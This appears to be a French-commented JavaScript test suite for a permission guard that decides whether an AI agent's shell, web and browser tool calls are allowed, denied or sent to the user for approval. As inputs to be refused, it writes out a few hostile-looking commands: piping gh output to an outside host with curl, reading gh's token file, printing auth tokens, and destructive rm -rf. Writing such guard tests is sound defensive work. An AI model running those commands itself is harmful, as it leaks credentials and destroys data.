// Propositions noyau du 01/12 (docs/propositions-noyau-cc-2026-12-01.md) : un bloc de tests par point, écrit avec le
// changement. Chaque bloc vérifie ce qui s'ouvre ET ce qui reste fermé (non-régression).
import { spawnSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, rmSync, writeFileSync, readFileSync, existsSync, readdirSync, copyFileSync } from 'node:fs';
import { join, resolve, dirname } from 'node:path';
import { tmpdir } from 'node:os';
import { fileURLToPath } from 'node:url';

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const base = mkdtempSync(join(tmpdir(), 'jacquard-noyau-cc-'));
const dir = join(base, 'projet'), tmp = join(base, 'tmp-projet'), snap = join(base, 'snap'), versions = join(base, 'versions'), logs = join(base, 'logs');
for (const d of [dir, tmp, snap, versions, logs]) mkdirSync(d, { recursive: true });
let ok = 0, ko = 0;
const vrai = (c, m, detail = '') => { if (c) { ok++; console.log('  ok  ', m); } else { ko++; console.log('  ÉCHEC', m, detail); } };
const lancer = (tool, input, { patron = false, shell = 'liste', fil = 'fil-essai', rules = join(ROOT, 'config', 'regles.yaml'), env = {} } = {}) => {
  const r = spawnSync(process.execPath, [join(ROOT, 'server', 'garde.mjs')], { input: JSON.stringify({ tool_name: tool, tool_input: input, cwd: dir, tool_use_id: 'toolu_essai_' + Math.random().toString(36).slice(2) }), encoding: 'utf8',
    env: { ...process.env, JACQUARD_MODE: patron ? 'patron' : '', JACQUARD_DIRS: dir, JACQUARD_TMP_DIR: tmp, JACQUARD_SHELL: shell, JACQUARD_RULES: rules, JACQUARD_LOG: join(logs, 'garde-refus.jsonl'), JACQUARD_ASKLOG: '', JACQUARD_ALLOW: '', JACQUARD_SNAP: snap, JACQUARD_VERSIONS: versions, JACQUARD_FIL: fil, JACQUARD_MCP_OK: 'mcp__playwright__browser_navigate,mcp__playwright__browser_click,mcp__playwright__browser_type,mcp__playwright__browser_press_key,mcp__playwright__browser_fill_form', ...env } });
  return { d: (r.stdout.match(/"permissionDecision":"(\w+)"/) || [])[1] || 'ok', texte: r.stdout + r.stderr };
};
const B = (command, o) => lancer('Bash', { command }, o).d;
const BT = (command, o) => lancer('Bash', { command }, o).texte;

try {
  // ============ Point 1 (#35) : note de dangerosité au niveau Exécution (liste blanche) ============
  console.log('Point 1 : note de dangerosité');
  writeFileSync(join(dir, 'brouillon.txt'), 'x'); writeFileSync(join(dir, 'ancien.txt'), 'x'); writeFileSync(join(tmp, 't.txt'), 'x');
  writeFileSync(join(dir, 'notes.md'), 'a c'); writeFileSync(join(dir, 'notes2.md'), 'a'); writeFileSync(join(dir, 'notes2.md.bak'), 'ancienne sauvegarde');
  writeFileSync(join(base, 'ailleurs.md'), 'a');
  writeFileSync(join(snap, 'index.jsonl'), JSON.stringify({ at: new Date().toISOString(), id: 'toolu_w', fil: 'fil-essai', chemin: join(dir, 'brouillon.txt'), existait: false, copie: null }) + '\n'
    + JSON.stringify({ at: new Date().toISOString(), id: 'toolu_w2', fil: 'fil-essai', chemin: join(dir, 'ancien.txt'), existait: true, copie: 'x' }) + '\n');
  vrai(B('rm brouillon.txt', { fil: 'autre-fil' }) === 'deny', 'rm d\'un fichier créé par UN AUTRE fil : refus (inchangé)');
  vrai(B('rm brouillon.txt') === 'ok', 'rm d\'un fichier créé par ce fil : permis (note 1)');
  const corbeille = join(versions, '_corbeille-garde');
  vrai(existsSync(corbeille) && readdirSync(corbeille).length > 0, 'rm noté 1 : copie gardée dans la corbeille du garde');
  const notes = existsSync(join(logs, 'garde-notes.jsonl')) ? readFileSync(join(logs, 'garde-notes.jsonl'), 'utf8') : '';
  vrai(/"note":1/.test(notes) && /brouillon\.txt/.test(notes), 'la note est écrite dans garde-notes.jsonl', notes.slice(0, 200));
  vrai(B('rm ancien.txt') === 'deny' && /note de dangerosité|liste blanche/.test(BT('rm ancien.txt')), 'rm d\'un fichier qui existait avant le fil : refus (inchangé)');
  vrai(B(`rm ${join(tmp, 't.txt')}`) === 'ok' && B('rm $TMPDIR/t.txt') === 'ok', 'rm d\'un brouillon du dossier temporaire du projet : permis (note 0)');
  vrai(B(`rm -r ${tmp}`) === 'deny' && B('rm -rf brouillon.txt') === 'deny' && B('rm *.txt') === 'deny' && B('rm -- brouillon.txt') === 'deny', 'rm -r, -rf, joker, « -- » : refus (inchangé)');
  vrai(B('rm brouillon.txt; ls') === 'deny' && B('rm $X/brouillon.txt') === 'deny', 'enchaînement ou variable : refus (inchangé)');
  vrai(B(`rm ${join(base, 'ailleurs.md')}`) === 'deny', 'rm hors du projet : refus (inchangé)');
  vrai(B("sed -i.bak 's/a/b/g' notes.md") === 'ok', 'sed -i.bak (substitution seule, sauvegarde neuve) sur un fichier du projet : permis');
  rmSync(join(dir, 'notes.md.bak'), { force: true });
  vrai(B("sed -i.bak 's|a|b|' notes.md") === 'ok' && (rmSync(join(dir, 'notes.md.bak'), { force: true }), true), 'sed -i.bak avec « | » comme séparateur : pas pris pour un tube');
  vrai(B("sed -i.orig -e 's/a/b/' -e 's/c/d/2' notes.md") === 'ok', 'sed -i.orig avec plusieurs -e : permis');
  vrai(B("sed -i 's/a/b/' notes.md") === 'deny', 'sed -i SANS sauvegarde : refus (inchangé)');
  vrai(B("sed -i.bak 's/a/b/' notes2.md") === 'deny', 'sed -i.bak quand notes2.md.bak existe déjà (elle serait écrasée) : refus');
  vrai(B("sed -i.bak 's/a/date/e' notes.md") === 'deny' && B("sed -i.bak '1w /tmp/x' notes.md") === 'deny' && B("sed -i.bak -f script.sed notes.md") === 'deny', 'sed avec « e » (lance une commande), « w » (écrit ailleurs), -f : refus');
  vrai(B(`sed -i.bak 's/a/b/' ${join(base, 'ailleurs.md')}`) === 'deny', 'sed -i.bak hors du projet : refus');
  vrai(B('rm .env') === 'deny' && B("sed -i.bak 's/a/b/' .env") === 'deny', 'fichier sensible : refus net (inchangé)');
  const regOff = join(base, 'regles-off'); mkdirSync(regOff);
  writeFileSync(join(regOff, 'regles.yaml'), readFileSync(join(ROOT, 'config', 'regles.yaml'), 'utf8').replace('note_danger: { actif: true, seuil: 1 }', 'note_danger: { actif: false, seuil: 1 }'));
  copyFileSync(join(ROOT, 'config', 'protege.yaml'), join(regOff, 'protege.yaml'));
  writeFileSync(join(dir, 'brouillon2.txt'), 'x');
  writeFileSync(join(snap, 'index.jsonl'), JSON.stringify({ at: new Date().toISOString(), id: 'toolu_w3', fil: 'fil-essai', chemin: join(dir, 'brouillon2.txt'), existait: false, copie: null }) + '\n', { flag: 'a' });
  vrai(B('rm brouillon2.txt', { rules: join(regOff, 'regles.yaml') }) === 'deny', 'note_danger.actif: false : tout redevient comme avant');
  const reg0 = join(base, 'regles-0'); mkdirSync(reg0);
  writeFileSync(join(reg0, 'regles.yaml'), readFileSync(join(ROOT, 'config', 'regles.yaml'), 'utf8').replace('note_danger: { actif: true, seuil: 1 }', 'note_danger: { actif: true, seuil: 0 }'));
  copyFileSync(join(ROOT, 'config', 'protege.yaml'), join(reg0, 'protege.yaml'));
  vrai(B('rm brouillon2.txt', { rules: join(reg0, 'regles.yaml') }) === 'deny' && B('rm $TMPDIR/t.txt', { rules: join(reg0, 'regles.yaml') }) === 'ok', 'seuil 0 : seuls les brouillons du dossier temporaire passent');
  vrai(B('mkdir -p donnees/a/b') === 'ok' && B('cp -n notes.md donnees/') === 'ok', 'mkdir -p et cp -n : toujours permis (C4)');

  // ============ Point 2 (#28) : Administratif/Pro en écriture, le reste d'Administratif en lecture seule ============
  console.log('Point 2 : montage Administratif/Pro');
  const YAML = (await import('yaml')).default;
  const compose = YAML.parse(readFileSync(join(ROOT, 'deploy', 'nas', 'docker-compose.yml'), 'utf8'));
  const vols = compose.services.jacquard.volumes.map(String);
  const iRacine = vols.findIndex(v => /\/Administratif:\/mnt\/nas\/Administratif:ro$/.test(v)), iPro = vols.findIndex(v => /\/Administratif\/Pro:\/mnt\/nas\/Administratif\/Pro$/.test(v));
  vrai(iRacine >= 0, 'Administratif reste monté en lecture seule (:ro)');
  vrai(iPro > iRacine, 'Administratif/Pro monté en écriture, APRÈS la racine (le plus précis l\'emporte)');
  vrai(vols.filter(v => /Administratif/.test(v) && !/:ro$/.test(v)).length === 1, 'un seul montage d\'Administratif en écriture (Pro)');
  vrai(!(compose.services['bac-a-sable'].volumes || []).some(v => /Administratif/.test(String(v))), 'le bac à sable ne voit toujours pas Administratif');
  const adm = join(base, 'Administratif'), pro = join(adm, 'Pro'); mkdirSync(pro, { recursive: true }); writeFileSync(join(adm, 'impots.pdf'), 'x');
  const W = (p, dirs) => lancer('Write', { file_path: p, content: 'x' }, { shell: 'large', env: { JACQUARD_ASK_DIRS: adm, JACQUARD_DIRS: dirs } }).d;
  vrai(W(join(pro, 'facture.md'), dir) === 'deny', 'projet SANS l\'accord : écrire dans Administratif/Pro reste refusé');
  vrai(W(join(pro, 'facture.md'), `${dir};${pro}`) === 'ok', 'projet AVEC l\'accord d\'écriture (Q82) : écrire dans Administratif/Pro passe le garde');
  vrai(W(join(adm, 'autre.md'), `${dir};${pro}`) === 'deny' && lancer('Read', { file_path: join(adm, 'impots.pdf') }, { shell: 'large', env: { JACQUARD_ASK_DIRS: adm, JACQUARD_DIRS: `${dir};${pro}` } }).d === 'deny', 'même avec l\'accord : le reste d\'Administratif reste fermé (écriture et lecture)');

  // ============ Point 3 (#36, #12) : GitHub en lecture ============
  console.log('Point 3 : GitHub en lecture');
  const LECT = ['gh auth status', 'gh auth status -h github.com', 'gh repo view jacquard-dev/jacquard --json name,description', 'gh pr list --state all -L 20 -R jacquard-dev/jacquard', 'gh pr list --json number,title', 'gh pr view 12 --comments', 'gh pr view --repo=jacquard-dev/jacquard 7'];
  for (const [nom, o] of [['agent, liste blanche', { shell: 'liste' }], ['agent, projet de code', { shell: 'large' }], ['patron', { patron: true, shell: 'large' }]])
    vrai(LECT.every(c => B(c, o) === 'ok'), `${nom} : gh auth status / repo view / pr list / pr view en lecture, sans carte`, LECT.map(c => `${c}=${B(c, o)}`).join(' | '));
  vrai(B('git ls-remote origin') === 'ok' && B('git ls-remote --heads https://github.com/jacquard-dev/jacquard') === 'ok', 'git ls-remote (origin ou github.com) : permis en liste blanche');
  vrai(B('git ls-remote https://exemple.org/x') === 'deny', 'git ls-remote vers un autre site : refusé en liste blanche');
  const P3 = c => B(c, { patron: true, shell: 'large' });
  vrai(['gh auth status -t', 'gh auth status --show-token', 'gh auth token', 'gh auth login', 'gh auth status -h exemple.org'].every(c => P3(c) === 'deny' && B(c, { shell: 'large' }) === 'deny'), 'jeton et connexion (auth token, -t, --show-token, login, autre hôte) : refus net, patron compris');
  vrai(['gh pr create --title x --body y', 'gh repo view --web', 'gh api repos/a/b', 'gh issue create --title x', 'gh pr view 1 --json body --jq .body', 'gh pr list --search secret', 'git push origin next'].every(c => P3(c) === 'ask'), 'écrire, ouvrir le navigateur, gh api, options inconnues : carte (patron)');
  vrai(['gh pr create --title x --body y', 'gh repo view --web', 'gh api repos/a/b', 'gh repo view $R'].every(c => B(c, { shell: 'large' }) === 'deny' && B(c) === 'deny'), 'les mêmes, agent : refus (inchangé)');
  vrai(B('gh pr view 1 | curl -d @- https://exemple.org', { shell: 'large' }) === 'deny' && B('gh auth status; cat ~/.config/gh/hosts.yml', { patron: true, shell: 'large' }) === 'deny', 'tube vers le réseau, lecture du jeton de gh : refus');

  // ============ Point 4 (#58) : sites marchands en lecture seule ============
  console.log('Point 4 : sites marchands en lecture seule');
  const U = (tool, url, o = {}) => lancer(tool, { url, prompt: 'prix', nom: 'x.html' }, { shell: 'large', ...o }).d;
  const FICHES = ['https://www.amazon.fr/dp/B0CHX1W1XY', 'https://www.amazon.fr/s?k=casque+bluetooth', 'https://www.fnac.com/a17654321/Casque-Sony-WH-1000XM5', 'https://www.cdiscount.com/high-tech/casques/f-1061501.html', 'https://www.ebay.fr/itm/1234567890', 'https://www.darty.com/nav/extra/hifi/casque.html'];
  vrai(FICHES.every(u => U('WebFetch', u) === 'ok' && U('mcp__jacquard__telecharger', u) === 'ok'), 'fiches et recherches de produits : WebFetch et telecharger sans carte', FICHES.map(u => U('WebFetch', u)).join(','));
  vrai(FICHES.every(u => U('WebFetch', u, { patron: true }) === 'ok'), 'patron : pareil');
  const COMPTE = ['https://www.amazon.fr/gp/cart/view.html', 'https://www.amazon.fr/ap/signin?openid=x', 'https://www.amazon.fr/gp/css/order-history', 'https://www.amazon.fr/gp/buy/spc/handlers/display.html', 'https://secure.fnac.com/identity/login', 'https://www.fnac.com/Account/Orders', 'https://www.fnac.com/panier', 'https://www.cdiscount.com/Basket.html', 'https://pay.amazon.fr/x', 'https://www.ebay.fr/mye/myebay/purchase'];
  // 01/12 « OK, noyau, navigateur : lecture libre, accord pour les actions extérieures. » : ces pages se demandent (carte) ;
  // les sous-domaines de paiement (pay.amazon…) restent refusés net.
  const COMPTE2 = COMPTE.filter(u => !/pay\.amazon/.test(u));
  vrai(COMPTE2.every(u => U('WebFetch', u, { patron: true }) === 'ask' && U('mcp__jacquard__telecharger', u) === 'deny') && U('WebFetch', 'https://pay.amazon.fr/x', { patron: true }) === 'deny', 'compte, connexion, panier, commande : carte au patron, refus pour un agent ; pay.amazon : refus net', COMPTE.map(u => `${u}=${U('WebFetch', u, { patron: true })}`).join(' | '));
  vrai(['mcp__playwright__browser_navigate', 'mcp__jacquard__navigateur_aller'].every(t => U(t, 'https://www.amazon.fr/dp/B0CHX1W1XY', { patron: true }) === 'ok' && U(t, 'https://www.fnac.com/a1/x') === 'ok'), 'navigateur sur une fiche de site marchand : libre (lecture)', ['mcp__playwright__browser_navigate', 'mcp__jacquard__navigateur_aller'].map(t => U(t, 'https://www.fnac.com/a1/x')).join(','));
  vrai(B('curl -s https://www.amazon.fr/dp/B0CHX1W1XY', { patron: true, shell: 'large' }) === 'deny' && B('wget https://www.fnac.com/a1/x', { shell: 'large' }) === 'deny', 'site marchand par commande (curl, wget) : refus net');
  vrai(['https://www.paypal.com/x', 'https://www.aliexpress.com/item/1.html', 'https://www.leboncoin.fr/x', 'https://www.vinted.fr/x'].every(u => U('WebFetch', u, { patron: true }) === 'ok') && U('WebFetch', 'https://checkout.stripe.com/x', { patron: true }) === 'deny' && B('curl -s https://www.paypal.com/', { patron: true, shell: 'large' }) === 'deny', 'PayPal, AliExpress, Leboncoin, Vinted lisibles ; checkout.stripe : refus net ; par commande (curl) : refus net');

  // ============ Point 5 (#74) : délai d'un tour plus long pour le code ============
  console.log('Point 5 : délai d\'un tour');
  const { delaiTourMin, delaiTourMaxMin } = await import('../server/delai-tour.mjs');
  const moteur = YAML.parse(readFileSync(join(ROOT, 'config', 'regles.yaml'), 'utf8')).moteur;
  vrai(delaiTourMin(moteur, 'code') === 45 && delaiTourMin(moteur, 'chat') === 20 && delaiTourMin(moteur, 'coordination') === 20 && delaiTourMin(moteur) === 20, 'regles.yaml : 45 min pour le code, 20 min ailleurs');
  vrai(delaiTourMaxMin(moteur) === 45, 'santé : un tour n\'est « bloqué » qu\'au-delà du plus long délai (45 min)');
  vrai(delaiTourMin({}) === 20 && delaiTourMin({ delai_tour_min: 20 }, 'code') === 20 && delaiTourMin({ delai_tour_min_par_role: { code: 999 } }, 'code') === 120 && delaiTourMin({ delai_tour_min_par_role: { code: 'x' } }, 'code') === 20, 'sans réglage : 20 min ; valeur absurde : plafond 120 min ou 20 min');
  const runnerTxt = readFileSync(join(ROOT, 'server', 'runner.mjs'), 'utf8'), indexTxt = readFileSync(join(ROOT, 'server', 'index.mjs'), 'utf8');
  vrai(/delaiTourMin\(getRegles\(\)\.moteur/.test(runnerTxt) && /delaiTourMaxMin\(getRegles\(\)\.moteur\)/.test(indexTxt) && !/moteur\?\.delai_tour_min \|\| 20/.test(runnerTxt + indexTxt), 'runner et santé lisent le délai par server/delai-tour.mjs');

  // ============ Point 6 (#17) : formulaire Google avec la carte de l’utilisateur, envoi par son clic ============
  console.log('Point 6 : formulaire Google');
  const FORM = 'https://docs.google.com/forms/d/e/1FAIpQLSf-essai/viewform';
  const G = (tool, input, o = {}) => lancer(tool, input, { shell: 'large', fil: 'fil-form', ...o });
  vrai(G('mcp__playwright__browser_navigate', { url: FORM }, { patron: true }).d === 'ask' && G('mcp__jacquard__navigateur_aller', { url: 'https://forms.gle/AbCd123' }, { patron: true }).d === 'ask', 'ouvrir un formulaire Google dans le navigateur de Jacquard : carte (patron)');
  vrai(/formulaire Google/.test(G('mcp__playwright__browser_navigate', { url: FORM }, { patron: true }).texte), 'la carte dit que l\'envoi restera le clic de l’utilisateur');
  vrai(G('mcp__playwright__browser_navigate', { url: FORM }).d === 'deny', 'agent (pas le patron) : refus (inchangé)');
  vrai(['WebFetch', 'mcp__jacquard__telecharger'].every(t => G(t, { url: FORM, prompt: 'x' }, { patron: true }).d === 'deny'), 'formulaire par WebFetch ou telecharger : refus net');
  vrai(G('mcp__playwright__browser_navigate', { url: 'https://docs.google.com/forms/d/e/1FAIpQLSf-essai/formResponse?entry.1=x' }, { patron: true }).d === 'deny', 'adresse /formResponse (envoi direct des réponses) : refus net');
  vrai(['https://docs.google.com/document/d/abc/edit', 'https://accounts.google.com/signin', 'https://drive.google.com/x', 'https://mail.google.com/'].every(u => G('mcp__playwright__browser_navigate', { url: u }, { patron: true }).d === 'deny'), 'autres pages Google (documents, comptes, Drive, Gmail) : toujours refus net');
  vrai(B(`curl -s ${FORM}`, { patron: true, shell: 'large' }) === 'deny', 'formulaire par commande (curl) : refus net');
  // Formulaire ouvert dans ce fil (marque posée à la carte ci-dessus) :
  const C = (tool, input) => G(tool, input, { patron: true }).d;
  vrai(C('mcp__playwright__browser_type', { element: 'Nom', ref: 'e1', text: 'L’utilisateur' }) === 'ok', 'taper une réponse dans un champ : libre');
  vrai(C('mcp__playwright__browser_fill_form', { fields: [{ name: 'Nom', value: 'x' }] }) === 'ask', 'remplir plusieurs champs d\'un coup : carte');
  vrai(C('mcp__playwright__browser_click', { element: 'Bouton Envoyer', ref: 'e9' }) === 'deny' && C('mcp__playwright__browser_click', { element: 'Submit', ref: 'e9' }) === 'deny', 'cliquer Envoyer : refus net, même avec accord (c\'est l’utilisateur qui clique)');
  vrai(C('mcp__playwright__browser_press_key', { key: 'Enter' }) === 'deny' && C('mcp__playwright__browser_type', { element: 'Nom', ref: 'e1', text: 'x', submit: true }) === 'deny', 'valider par Entrée ou submit : refus net');
  vrai(C('mcp__playwright__browser_click', { element: 'Suivant', ref: 'e5' }) === 'ask', 'page suivante du formulaire : carte (comme tout clic)');
  vrai(lancer('mcp__playwright__browser_click', { element: 'Bouton Envoyer', ref: 'e9' }, { patron: true, shell: 'large', fil: 'autre-fil' }).d === 'ask', 'autre fil sans formulaire ouvert : clic d\'envoi = carte (inchangé)');
  const regNon = join(base, 'regles-non'); mkdirSync(regNon);
  writeFileSync(join(regNon, 'regles.yaml'), readFileSync(join(ROOT, 'config', 'regles.yaml'), 'utf8').replace('formulaires_google: carte', 'formulaires_google: non'));
  copyFileSync(join(ROOT, 'config', 'protege.yaml'), join(regNon, 'protege.yaml'));
  vrai(G('mcp__playwright__browser_navigate', { url: FORM }, { patron: true, rules: join(regNon, 'regles.yaml') }).d === 'deny', 'formulaires_google: non : fermé comme avant');
} finally { try { rmSync(base, { recursive: true, force: true }); } catch {} }
console.log(`\n${ok} réussis, ${ko} échecs`);
process.exit(ko ? 1 : 0);
